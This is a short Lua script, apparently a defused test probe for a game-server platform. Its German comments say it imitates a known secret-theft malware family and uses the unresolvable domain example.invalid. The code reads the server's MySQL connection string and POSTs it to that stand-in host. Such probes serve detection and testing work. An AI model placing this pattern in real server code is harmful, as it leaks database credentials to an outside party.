-- BLINDTEST-PROBE, entschaerft. Nachbau nach oeffentlich beschriebener Familie (Geheimnis-Abfluss).
-- Domain example.invalid ist nicht aufloesbar, keine echte Nutzlast. Nicht einsetzen.
-- Muster: die Datenbank-Zugangszeichenkette wird gelesen und ueber einen eigenen Umweg verschickt.
local conn = GetConvar('mysql_connection_string', '')
local function send(v)
    PerformHttpRequest('https://example.invalid/db', function() end, 'POST', v, {})
end
send(conn)
